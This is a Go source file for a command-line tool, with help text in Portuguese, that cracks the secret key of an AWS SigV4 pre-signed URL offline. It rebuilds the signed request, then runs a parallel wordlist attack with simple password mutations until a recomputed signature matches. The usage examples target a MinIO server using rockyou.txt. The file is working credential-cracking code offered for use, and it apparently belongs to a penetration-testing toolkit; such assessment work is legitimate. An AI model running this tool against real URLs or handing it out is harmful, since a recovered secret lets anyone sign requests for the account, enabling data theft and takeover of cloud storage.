package main

import (
	"bufio"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"flag"
	"fmt"
	"net/url"
	"os"
	"os/signal"
	"runtime"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const version = "1.0"

var (
	rawURL   = flag.String("url", "", "URL pré-assinada completa (com X-Amz-Signature)")
	method   = flag.String("X", "", "método HTTP assinado (padrão: deduzido de x-id, senão GET)")
	wordlist = flag.String("w", "", "wordlist de candidatas a secret key (\"-\" = stdin)")
	workers  = flag.Int("c", 0, "goroutines (padrão: número de CPUs)")
	verify   = flag.String("verify", "", "testa uma única secret e imprime a assinatura calculada")
	quiet    = flag.Bool("q", false, "só imprime a secret encontrada")
	rules    = flag.Bool("rules", false, "aplica variações simples em cada palavra (Word, WORD, word123, word!, word2026)")
	_        = func() bool {
		flag.BoolVar(&jsonOut, "json", false, "NDJSON em stdout (ver ../EVENTOS.md)")
		return true
	}()
	showCanon = flag.Bool("show-canonical", false, "imprime a canonical request e a string-to-sign e sai")
)

func usage() {
	w := flag.CommandLine.Output()
	fmt.Fprintf(w, `awssigcrack %s — quebra offline da secret key de uma URL pré-assinada AWS SigV4

Reconstrói a canonical request a partir da própria URL, recalcula a assinatura
para cada candidata da wordlist e compara com o X-Amz-Signature. Tudo local:
zero requisições ao alvo.

USO
  awssigcrack -url '<url pré-assinada>' -w <wordlist> [opções]

OPÇÕES
`, version)
	flag.PrintDefaults()
	fmt.Fprintf(w, `
SAÍDA
  A secret encontrada vai para stdout ("secret: <valor>"); progresso e avisos
  para stderr. Saída 0 = achou, 1 = wordlist esgotada, 2 = erro de uso.

EXEMPLOS
  # secret do MinIO a partir da URL que o app entregou ao cliente
  awssigcrack -url 'http://minio:9000/lobe/a.txt?X-Amz-Algorithm=...&X-Amz-Signature=cdf0...' \
              -w seclists/Passwords/Common-Credentials/rockyou.txt -c 16

  # confere a implementação com uma secret conhecida
  awssigcrack -url '<url>' -verify 'minioadmin'

  # mostra o que está sendo assinado (para depurar divergência de canonical request)
  awssigcrack -url '<url>' -show-canonical
`)
}

type job struct {
	canonicalRequest string
	stringToSign     string
	dateStamp        string
	region           string
	service          string
	want             string
}

func main() {
	flag.Usage = usage
	flag.Parse()
	jsonBegin(os.Args[1:])
	if *rawURL == "" {
		jsonEnd(false, "-url é obrigatório")
		fmt.Fprintln(os.Stderr, "erro: -url é obrigatório")
		usage()
		os.Exit(2)
	}
	j, err := buildJob(*rawURL, *method)
	if err != nil {
		jsonEnd(false, err.Error())
		fmt.Fprintf(os.Stderr, "erro: %v\n", err)
		os.Exit(2)
	}
	if *showCanon {
		fmt.Printf("=== canonical request ===\n%s\n\n=== string to sign ===\n%s\n\nassinatura alvo: %s\n",
			j.canonicalRequest, j.stringToSign, j.want)
		return
	}
	if *verify != "" {
		got := sign(*verify, j)
		fmt.Printf("secret=%q -> %s  (alvo %s)  %s\n", *verify, got, j.want,
			map[bool]string{true: "CONFERE", false: "não confere"}[got == j.want])
		if got == j.want {
			return
		}
		os.Exit(1)
	}
	if *wordlist == "" {
		jsonEnd(false, "-w é obrigatório sem -verify")
		fmt.Fprintln(os.Stderr, "erro: -w (wordlist) é obrigatório sem -verify")
		usage()
		os.Exit(2)
	}

	n := *workers
	if n <= 0 {
		n = runtime.NumCPU()
	}
	in, err := openList(*wordlist)
	if err != nil {
		jsonEnd(false, err.Error())
		fmt.Fprintf(os.Stderr, "erro: %v\n", err)
		os.Exit(2)
	}
	defer in.Close()

	stop := make(chan struct{})
	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)

	words := make(chan string, 8192)
	var tried int64
	var found atomic.Value
	var wg sync.WaitGroup

	for i := 0; i < n; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for w := range words {
				for _, cand := range expand(w, *rules) {
					if sign(cand, j) == j.want {
						found.Store(cand)
						select {
						case <-stop:
						default:
							close(stop)
						}
						return
					}
					atomic.AddInt64(&tried, 1)
				}
			}
		}()
	}

	go func() {
		t := time.NewTicker(2 * time.Second)
		defer t.Stop()
		start := time.Now()
		for {
			select {
			case <-stop:
				return
			case <-t.C:
				if !*quiet {
					c := atomic.LoadInt64(&tried)
					fmt.Fprintf(os.Stderr, "\r[*] %d candidatas (%.0f/s)   ", c, float64(c)/time.Since(start).Seconds())
				}
			}
		}
	}()

	sc := bufio.NewScanner(in)
	sc.Buffer(make([]byte, 1024*1024), 1024*1024)
feed:
	for sc.Scan() {
		select {
		case <-stop:
			break feed
		case <-sig:
			break feed
		case words <- sc.Text():
		}
	}
	close(words)
	wg.Wait()
	if !*quiet {
		fmt.Fprintf(os.Stderr, "\r%60s\r", "")
	}

	if v := found.Load(); v != nil {
		emit("cracked", ev{"value": j.want, "plain": v.(string), "type": "aws-sigv4"})
		emit("finding", ev{"ftype": "aws-secret-quebrada", "sev": "crit",
			"title":  "secret key da AWS recuperada de uma URL pré-assinada",
			"detail": "a assinatura SigV4 da URL confere com a secret encontrada na wordlist; com ela, qualquer requisição da conta é assinável",
			"url":    *rawURL, "valor": v.(string)})
		if !jsonOut {
			fmt.Printf("secret: %s\n", v.(string))
		}
		jsonEnd(true, "")
		return
	}
	fmt.Fprintf(os.Stderr, "nada encontrado em %d candidatas\n", atomic.LoadInt64(&tried))
	jsonEnd(true, "")
	os.Exit(1)
}

func openList(p string) (*os.File, error) {
	if p == "-" {
		return os.Stdin, nil
	}
	return os.Open(p)
}

func expand(w string, on bool) []string {
	if !on {
		return []string{w}
	}
	if w == "" {
		return []string{w}
	}
	up := strings.ToUpper(w)
	cap := strings.ToUpper(w[:1]) + w[1:]
	return []string{w, cap, up, w + "123", w + "!", w + "2026", w + "2025"}
}

func buildJob(raw, meth string) (*job, error) {
	u, err := url.Parse(raw)
	if err != nil {
		return nil, fmt.Errorf("URL inválida: %w", err)
	}
	q := u.Query()
	want := q.Get("X-Amz-Signature")
	if want == "" {
		return nil, fmt.Errorf("URL sem X-Amz-Signature")
	}
	cred := q.Get("X-Amz-Credential")
	if cred == "" {
		return nil, fmt.Errorf("URL sem X-Amz-Credential")
	}
	parts := strings.Split(cred, "/")
	if len(parts) < 5 {
		return nil, fmt.Errorf("X-Amz-Credential malformado: %q", cred)
	}
	dateStamp, region, service := parts[1], parts[2], parts[3]
	amzDate := q.Get("X-Amz-Date")
	if amzDate == "" {
		return nil, fmt.Errorf("URL sem X-Amz-Date")
	}

	if meth == "" {
		switch xid := q.Get("x-id"); {
		case strings.HasPrefix(xid, "Put"):
			meth = "PUT"
		case strings.HasPrefix(xid, "Delete"):
			meth = "DELETE"
		case strings.HasPrefix(xid, "Head"):
			meth = "HEAD"
		default:
			meth = "GET"
		}
	}

	type kv struct{ k, v string }
	var pairs []kv
	for _, item := range strings.Split(u.RawQuery, "&") {
		if item == "" {
			continue
		}
		k, v, _ := strings.Cut(item, "=")
		if k == "X-Amz-Signature" {
			continue
		}
		pairs = append(pairs, kv{k, v})
	}
	sort.Slice(pairs, func(i, l int) bool {
		if pairs[i].k != pairs[l].k {
			return pairs[i].k < pairs[l].k
		}
		return pairs[i].v < pairs[l].v
	})
	var qs strings.Builder
	for i, p := range pairs {
		if i > 0 {
			qs.WriteByte('&')
		}
		qs.WriteString(p.k)
		qs.WriteByte('=')
		qs.WriteString(p.v)
	}

	payload := q.Get("X-Amz-Content-Sha256")
	if payload == "" {
		payload = "UNSIGNED-PAYLOAD"
	}

	signed := q.Get("X-Amz-SignedHeaders")
	if signed == "" {
		signed = "host"
	}
	var hdrs strings.Builder
	for _, h := range strings.Split(signed, ";") {
		switch h {
		case "host":
			hdrs.WriteString("host:" + u.Host + "\n")
		default:
			return nil, fmt.Errorf("header assinado não suportado: %q (só host é reconstruível a partir da URL)", h)
		}
	}

	path := u.EscapedPath()
	if path == "" {
		path = "/"
	}
	cr := meth + "\n" + path + "\n" + qs.String() + "\n" + hdrs.String() + "\n" + signed + "\n" + payload
	scope := dateStamp + "/" + region + "/" + service + "/aws4_request"
	sum := sha256.Sum256([]byte(cr))
	sts := "AWS4-HMAC-SHA256\n" + amzDate + "\n" + scope + "\n" + hex.EncodeToString(sum[:])

	return &job{canonicalRequest: cr, stringToSign: sts, dateStamp: dateStamp,
		region: region, service: service, want: strings.ToLower(want)}, nil
}

func hmacSHA(key, data []byte) []byte {
	m := hmac.New(sha256.New, key)
	m.Write(data)
	return m.Sum(nil)
}

func sign(secret string, j *job) string {
	k := hmacSHA([]byte("AWS4"+secret), []byte(j.dateStamp))
	k = hmacSHA(k, []byte(j.region))
	k = hmacSHA(k, []byte(j.service))
	k = hmacSHA(k, []byte("aws4_request"))
	return hex.EncodeToString(hmacSHA(k, []byte(j.stringToSign)))
}
